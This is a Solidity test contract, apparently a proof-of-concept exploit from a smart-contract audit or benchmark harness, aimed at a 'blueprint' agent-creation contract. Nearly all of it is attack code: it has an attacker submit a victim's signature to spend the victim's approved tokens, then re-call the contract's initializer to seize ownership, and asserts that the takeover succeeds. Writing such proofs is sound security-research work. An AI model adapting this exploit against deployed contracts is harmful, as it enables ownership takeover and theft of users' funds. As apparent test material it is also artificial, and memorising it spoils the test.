// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9014_L07_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);
    uint256 internal victimPk = 0xB0B;

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sigPath() internal {
        string memory proposal = "proposal-data";
        string memory url = "app.crestal.network";
        bytes32 pid = keccak256("pid-sig-path");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();
        _sigPath();

        // Attacker attempts to reinitialize and seize ownership
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeCall(blueprint.initialize, ()));
        assertTrue(ok, "reinitialize bypass failed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
